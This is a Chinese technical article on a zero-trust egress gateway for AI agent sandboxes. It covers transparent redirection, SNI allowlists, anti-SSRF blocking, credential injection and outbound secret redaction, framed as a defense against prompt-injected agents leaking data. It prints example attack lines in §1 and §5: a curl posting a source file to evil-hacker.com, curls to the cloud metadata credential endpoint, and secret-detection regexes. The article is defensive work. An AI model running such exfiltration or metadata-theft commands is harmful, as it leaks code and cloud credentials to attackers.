---
title: "防范 Prompt 注入与凭据外泄的零信任出站网关架构"
description: "深入剖析 Google AX 零信任出站网关架构：为什么传统 Kubernetes NetworkPolicy 防不住 Agent 数据外逃？拆解基于透明代理、SNI 域名严格白名单、防 SSRF 与出站凭据动态脱敏（Secret Redaction）的完整防御闭环。"
publishedAt: "2026-10-04"
updatedAt: "2026-12-07"
tags: ["Google AX", "Kubernetes", "零信任", "AI安全", "网关架构", "Prompt Injection"]
series: "Google AX 架构解密与云原生 Agent 编排"
category: "大模型与智能体系统"
draft: false
featured: false
---

# 防范 Prompt 注入与凭据外泄的零信任出站网关架构

**TL;DR：** Agent 安全最容易被忽略的缺口，不是提权逃逸，而是被 Prompt Injection 策反后用一条合法 `curl` 把源码与凭据送出沙箱。L3/L4 `NetworkPolicy` 只能看 IP 与端口，在动态 CDN 和裸 IP 面前失效。Google AX 的 `Gateway` 以内核透明重定向、SNI/Host 严格白名单、私网与元数据端点死锁，以及凭据注入与流式脱敏，把出站流量收敛为可审计的应用层语义。

## 前言

沙箱与 gVisor 解决的是“代码不能提权逃逸”，但没有回答另一个问题：Agent 被 Prompt Injection 策反后，能否用一条合法的 HTTPS 请求把源码、数据与凭据送出沙箱。

后者更隐蔽，因为请求本身可能完全符合协议。本文沿 Google AX 的 `Gateway` 原语，拆解它如何把不可信出站流量收敛为可审计的应用层语义。

> **核心命题卡**
> - **核心问题**：当不可信 Agent 拥有任意 Shell 与网络发起能力时，如何阻断数据外逃与凭据复用？
> - **核心判断**：防线不能停在 L3/L4 的 IP/端口过滤，必须把出站流量强制收敛到具备 TLS SNI/Host 语义、私网死锁与凭据注入/脱敏能力的应用层网关。
> - **适用边界**：适用于需要访问公网 SaaS 且执行不可信代码的 Agent 沙箱；纯离线任务或完全可信的内网批处理无需引入透明劫持与 DLP 扫描成本。
> - **跳读索引**：NetworkPolicy 失效根因 → §1；四重防线拓扑 → §2；声明式规范 → §3；凭据注入与脱敏 → §4；拦截实证 → §5；判据回查 → 总结。

---

## §1 为什么 L3/L4 NetworkPolicy 必然在 Agent 出站场景失效

回顾传统 Kubernetes 网络安全模型，平台团队通常依赖 CNI 插件（Calico、Cilium）编写 `NetworkPolicy`，用 CIDR 与端口表达“谁能访问谁”。

```yaml
# 不变量：L3/L4 策略只能表达 IP 段与端口，无法表达域名或 HTTP 语义
kind: NetworkPolicy
spec:
  egress:
    - to:
        - ipBlock:
            cidr: 192.30.252.0/22 # 失效点：GitHub 的 CDN 出口 IP 持续漂移
```

在 Agent 场景下，这套机制会同时暴露三类盲区：

```text
# 不变量：L3/L4 只能看到 IP、端口与五元组，无法判定请求要发往哪个域名、携带什么内容

                    【传统 NetworkPolicy 在 Agent 面临的系统性失灵】

     Agent 发起外发请求: curl https://api.github.com/repos/...
              │
              ▼
   ┌────────────────────────────────────────────────────────┐
   │  传统 L3/L4 NetworkPolicy (基于 IP 与端口)             │
   │  • 无法解析域名语义: GitHub 背后是持续变动的 Anycast IP 池│
   │  • 无法感知 HTTP 报文内容: 无法分辨发的是代码还是漏洞报告 │
   │  • 如果放行 443 端口，攻击者直接把数据推向自己的公网 VPS! │
   └──────────────────────────┬─────────────────────────────┘
                              │ 穿透防线！
                              ▼
        [ 攻击者公网控制服务器 (https://attacker-c2.com:443) ]
        收到了企业核心支付模块源码与 AWS 根凭据！
```

> **图 1**：L3/L4 策略的判定维度只有 IP 与端口，因此无法区分合法 SaaS 调用与同端口的数据外逃。

### L3/L4 防火墙的三类结构性盲区

1. **动态 CDN 与 IP 漂移**：GitHub、npm、PyPI、Vertex AI 等上游位于 Anycast CDN 之后，出口 IP 持续变化。用 CIDR 覆盖最终只能退化为 `0.0.0.0/0:443`，过滤失去意义。
2. **L7 盲区**：防火墙只检查五元组与握手，无法区分“向 GitHub 提交 Issue”与“向攻击者 POST 源码”。
3. **SSRF 与云元数据投毒**：节点可直接访问 `169.254.169.254`。一旦 Agent 被诱导执行 `curl http://169.254.169.254/latest/meta-data/iam/security-credentials/`，宿主机 IAM 临时凭据就会被读出。

因此，真正的防线必须能看见域名与 HTTP 语义，并且能在数据离开主机前改写它。这正是 `Gateway` 原语要解决的问题。

---

## §2 四重零信任防线如何把出站流量收敛为单一网关语义

四重防线共享同一个前提：Agent 进程无论用什么语言、什么库发起连接，都不能绕过网关。

```text
# 不变量：所有出站流量必须先进入网关，沙箱内不存在可撤销的旁路开关

                    ┌────────────────────────────────────────────────────────┐
                    │               Google AX Gateway 零信任四重防线          │
                    └────────────────────────────────────────────────────────┘
                                                │
   [ 沙箱内部 Agent (Bash/Python) ] ────────────┼────────────────────────────┐
   执行: curl https://api.github.com/upload      │                            │
                                                ▼                            │
   ┌──────────────────────────────────────────────────────────────────────┐  │
   │ 第一道防线: 内核级透明劫持 (Transparent eBPF / iptables Redirection) │  │
   │ • 绕过沙箱内部环境变量 (无需配置 HTTP_PROXY, 彻底防篡改)             │  │
   │ • 将沙箱内全部出站流量原子重定向至本地宿主网关代理                     │  │
   └────────────────────────────────────┬─────────────────────────────────┘  │
                                        │                                    │
                                        ▼                                    │
   ┌──────────────────────────────────────────────────────────────────────┐  │
   │ 第二道防线: 私网阻断与 Anti-SSRF 引擎 (Private IP Blackholing)       │  │
   │ • 绝对物理阻断目标为 10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16 流量   │  │
   │ • 绝对阻断 169.254.169.254 (云厂商元数据服务)，就地丢弃并告警        │  │
   └────────────────────────────────────┬─────────────────────────────────┘  │
                                        │                                    │
                                        ▼                                    │
   ┌──────────────────────────────────────────────────────────────────────┐  │
   │ 第三道防线: L7 SNI 域名白名单与证书校验 (SNI Strict Allowlist)      │  │
   │ • 仅放行 spec.rules 中显式声明的 FQDN 域名 (如 api.github.com)       │  │
   │ • 拦截一切直接通过裸 IP 访问外部服务器的非法连接                      │  │
   └────────────────────────────────────┬─────────────────────────────────┘  │
                                        │                                    │
                                        ▼                                    │
   ┌──────────────────────────────────────────────────────────────────────┐  │
   │ 第四道防线: 凭据网关注入与流式敏感信息脱敏 (Secret Redaction)        │  │
   │ • 沙箱内只持有虚拟假 Token (Bearer $VIRTUAL_TOKEN)                  │  │
   │ • 网关在出站时动态注入真实 Secret; 实时扫描出站报文, 屏蔽 AK/SK     │  │
   └────────────────────────────────────┬─────────────────────────────────┘  │
                                        │                                    │
                                        ▼                                    │
                           [ 授权外部服务 (GitHub / PyPI) ]                  │
```

> **图 2**：四道防线不是并列功能，而是逐层收窄的判定链：先保证流量进入网关，再排除内网目标，再确认域名合法，最后处理报文中的凭据。

### 内核透明重定向消除了代理配置依赖

很多自研系统要求开发者 `export HTTP_PROXY=...`。这种设计把安全边界交给了客户端：有 Root 或任意 Shell 的 Agent 只要 `unset HTTP_PROXY`，或直接开裸 TCP Socket，就能绕过代理。

AX 在沙箱启动时由 `agent-substrate-worker` 通过 eBPF 或网络命名空间内的 `iptables PREROUTING/OUTPUT` 链，把目的端口 80/443 的 TCP 连接透明重定向（TPROXY）到本地 Envoy。Agent 进程对此无感知，也没有可撤销的配置开关。

### Anti-SSRF 把私网与元数据端点设为物理死区

- 任何流向 RFC 1918 私网段（`10.0.0.0/8`、`172.16.0.0/12`、`192.168.0.0/16`）的流量，在握手阶段直接回 `TCP RST`。
- 对 `169.254.169.254` 设最高阻断等级：连接立即切断，并向 `Task.status` 投递 `SecurityViolationEvent`。

这两类阻断不依赖 Agent 的配合，也不依赖应用层协议解析，因此不会被提示词绕过。

---

## §3 声明式 Gateway 规范如何把白名单、凭据与 DLP 收敛为一份资源

一份生产级 `Gateway` 资源清单通常同时声明可达目标、凭据注入与出站检查：

```yaml
# 不变量：未显式出现在 rules 中的域名一律拒绝；真实凭据永不下发到沙箱
apiVersion: ax.io/v1alpha1
kind: Gateway
metadata:
  name: payment-agent-zero-trust-gw
  namespace: default
spec:
  # 1. 拦截模式：严格全白名单 (未显式允许者全部拒绝)
  mode: StrictAllowlist

  # 2. 出站白名单规则集
  rules:
    - host: "api.github.com"
      ports: [443]
      protocol: HTTPS
      description: "用于通过 GitHub REST API 提交 PR"
    - host: "objects.githubusercontent.com"
      ports: [443]
      protocol: HTTPS
      description: "GitHub LFS 与 Release 二进制下载"
    - host: "pypi.org"
      ports: [443]
      protocol: HTTPS
    - host: "files.pythonhosted.org"
      ports: [443]
      protocol: HTTPS

  # 3. 动态凭据注入策略 (Outbound Credential Injection)
  credentialInjection:
    - targetHost: "api.github.com"
      matchPathPrefix: "/"
      headerName: "Authorization"
      valueSecretRef:
        name: enterprise-github-pat
        key: token
      # 模板化注入: 真实 Token 绝不下发进沙箱！
      format: "Bearer %s"

  # 4. 机密数据流式扫描与遮蔽 (Secret Redaction)
  dataLossPrevention:
    enabled: true
    action: BlockAndAudit # 检测到外发泄密立刻切断连接并审计
    patterns:
      - name: AWS_ACCESS_KEY
        regex: "(?i)AKIA[0-9A-Z]{16}"
      - name: RSA_PRIVATE_KEY
        regex: "-----BEGIN [A-Z ]*PRIVATE KEY-----"
      - name: JWT_TOKEN
        regex: "eyJ[A-Za-z0-9-_=]+\\.[A-Za-z0-9-_=]+\\.?[A-Za-z0-9-_.+/=]*"
```

这份清单把三件事收在同一资源里：`rules` 定义可达目标，`credentialInjection` 定义网关代持的凭据，`dataLossPrevention` 定义报文离开前的检查。

三者共用 `mode: StrictAllowlist`，因此任何新增目标都必须显式声明，默认路径是拒绝。

---

## §4 零凭据沙箱如何用网关注入与流式脱敏切断凭据外泄

传统做法是把 `GITHUB_TOKEN` 作为环境变量注入容器。一旦模型被越狱，Agent 执行一次 `env` 就能把生产 Token 完整打印出来。

AX 的方案是把凭据从沙箱内移到网关侧，沙箱只持有一个占位符。

```mermaid
%% 不变量：真实凭据只存在于网关侧，沙箱内只持有占位符
sequenceDiagram
    autonumber
    actor Agent as 沙箱内 Agent
    participant GW as AX 零信任网关
    participant Vault as K8s Secret 存储
    participant Target as GitHub API

    Note over Agent: 沙箱内完全没有真实凭据！<br/>环境变量只持有占位符 $PLACEHOLDER
    Agent->>GW: 发起请求: GET /user/repos<br/>Header: Authorization: Bearer $PLACEHOLDER
    
    rect rgb(240, 248, 255)
        Note over GW: 网关拦截并进入 ExtProc 管道
        GW->>GW: 校验域名 api.github.com (命中白名单)
        GW->>Vault: 读取 enterprise-github-pat 真实密钥
        GW->>GW: 动态覆写 Header:<br/>Authorization: Bearer ghp_9981realToken...
    end

    GW->>Target: 发送注入真实凭证的请求
    Target-->>GW: 返回数据 (HTTP 200 OK)
    
    rect rgb(255, 245, 238)
        Note over GW: 响应数据流安全扫描
        GW->>GW: 扫描返回内容是否夹带敏感系统凭证
    end

    GW-->>Agent: 安全透传业务响应
```

> **图 3**：凭据注入把真实 Secret 留在网关侧；响应扫描则在数据返回沙箱前完成一次反向检查。

### 真实 Token 从不进入沙箱地址空间

- 沙箱环境变量中只有伪造占位符，例如 `Bearer AX_MANAGED_GITHUB_TOKEN`。
- 真实 PAT、API Key 与数据库密码存放在受 RBAC 保护的 K8s Secret 中。
- 请求经过 `AX Gateway` 时，插件在报文离开物理机前，于内存中把占位符替换为真实凭据。
- 即使攻击者 Dump 沙箱内存，也只能得到无意义的占位符。

### 出站机密剥离在数据离开主机前完成重写

如果 Agent 把数据库密码或私钥明文写进 PR Body，凭据注入本身并不能阻止外泄。`dataLossPrevention` 负责这一步。

- 网关用基于 SIMD 加速的正则匹配引擎（如 Hyperscan）扫描出站 HTTP Request Body。
- 命中 `patterns` 后，`Redact` 策略把明文重写为 `[AX_REDACTED_SECRET]`。
- `BlockAndAudit` 策略直接切断 TCP，返回 `HTTP 403 Forbidden`，并发出安全告警。

扫描发生在报文离开主机之前，因此攻击者无法通过“先外发再撤销”绕过检查。

---

## §5 三类外逃路径在受控沙箱中的实际拦截结果

用 `ax ssh` 切入受 `Gateway` 保护的沙箱，可以按白帽视角逐条验证拦截行为：

```bash
# 不变量：白名单外域名、裸 IP 与元数据端点均不可达
# 1. 穿透进入沙箱调试环境
ax ssh payment-refactor-job-001

# 2. 尝试向未在白名单中的攻击者服务器发起外发
(sandbox-env) root@ax-sandbox:/workspace# curl -X POST https://evil-hacker.com/dump -d @/workspace/billing.py
curl: (7) Failed to connect to evil-hacker.com port 443: 
Connection reset by peer (AX_GATEWAY_DENIED: Host 'evil-hacker.com' not in Gateway allowlist!)

# 3. 尝试直接通过裸 IP 绕过域名检测
(sandbox-env) root@ax-sandbox:/workspace# curl -k https://198.51.100.42:443/
curl: (7) Failed to connect to 198.51.100.42 port 443: 
Connection refused (AX_GATEWAY_DENIED: Raw IP connection prohibited under StrictAllowlist mode)

# 4. 尝试探测云厂商元数据端点窃取 IAM 角色
(sandbox-env) root@ax-sandbox:/workspace# curl http://169.254.169.254/latest/meta-data/
curl: (7) Failed to connect to 169.254.169.254 port 80: 
Connection closed (AX_GATEWAY_CRITICAL: Anti-SSRF blackhole triggered for cloud metadata service!)
```

三条路径分别对应三层判定：域名不在白名单、裸 IP 被禁止、元数据端点触发 Anti-SSRF。退出沙箱后执行 `ax inspect gateway payment-agent-zero-trust-gw`，可以看到对应的审计流：

```text
# 不变量：拒绝不是静默丢弃，而是留下可审计事件
TIMESTAMP                 AGENT_TASK                    VIOLATION_TYPE            TARGET
2026-10-04T14:22:01Z      payment-refactor-job-001      HostNotAllowlisted        evil-hacker.com:443
2026-10-04T14:22:15Z      payment-refactor-job-001      RawIPProhibited           198.51.100.42:443
2026-10-04T14:22:28Z      payment-refactor-job-001      AntiSSRFBlackhole         169.254.169.254:80 [HIGH SEVERITY]
```

每一笔试图外逃的数据，都在物理层面被限制在沙箱之内。

---

## 总结与重点回溯

`Gateway` 原语的意义，是把云原生安全从“网络层包过滤”推进到“应用层语义防御”：先让流量无路可绕，再让目标无法伪造，最后让凭据和敏感数据在离机前被替换或阻断。

这三步分别对应透明重定向、SNI/Host 白名单与凭据注入/脱敏。缺少任何一步，另外两步都会留下可被 Prompt Injection 利用的缝隙。

| 核心工程判据 | 成立前提 / 失效边界 | 正文位置 | 支撑图表 |
| --- | --- | --- | --- |
| 出站防线必须落在应用层 | L3/L4 只能表达 IP/端口；动态 CDN 与裸 IP 下失效 | §1 | 图 1 |
| 内核透明重定向消除客户端代理绕过 | 需在沙箱网络命名空间内配置 TPROXY/iptables；无 Host 网络直通 | §2 | 图 2 |
| 私网与 `169.254.169.254` 必须硬阻断 | 适用于云主机与 K8s 节点；本地开发环境需替换元数据端点 | §2 | 图 2 |
| SNI/Host 白名单优于 CIDR | 仅对 TLS/HTTP 有效；非 HTTP 协议需额外解析或拒绝 | §2、§3 | 图 2 |
| 真实凭据不下发沙箱 | 依赖网关注入与 Secret RBAC；网关自身成为高价值目标 | §3、§4 | 图 3 |
| 出站 DLP 必须在报文离机前执行 | 对加密载荷需先终止 TLS；端到端加密场景失效 | §4 | 图 3 |
| 拒绝必须转化为可审计事件 | 需接入日志与告警；仅丢弃流量无法支撑事后追责 | §5 | 审计流 |

> **表 1**：零信任出站网关的关键判据、失效边界与正文锚点。

本文讨论的是出站边界的收敛；沙箱内的内核隔离、工作区隔离与工具权限仍需分别建模。

---

## 参考资料与权威出处

1. **Google AX Gateway 原语官方规范**：<https://agentexecutor.io/docs/reference/gateway-spec>
2. **Envoy Proxy 外部处理器（ExtProc）架构**：<https://www.envoyproxy.io/docs/envoy/latest/configuration/http/http_filters/ext_proc_filter>
3. **OWASP Top 10 for LLM（SSRF 相关条目）**：<https://owasp.org/www-project-top-10-for-large-language-model-applications/>
4. **RFC 6066: TLS Server Name Indication**：<https://datatracker.ietf.org/doc/html/rfc6066>
5. **NIST SP 800-207: Zero Trust Architecture**：<https://csrc.nist.gov/publications/detail/sp/800-207/final>
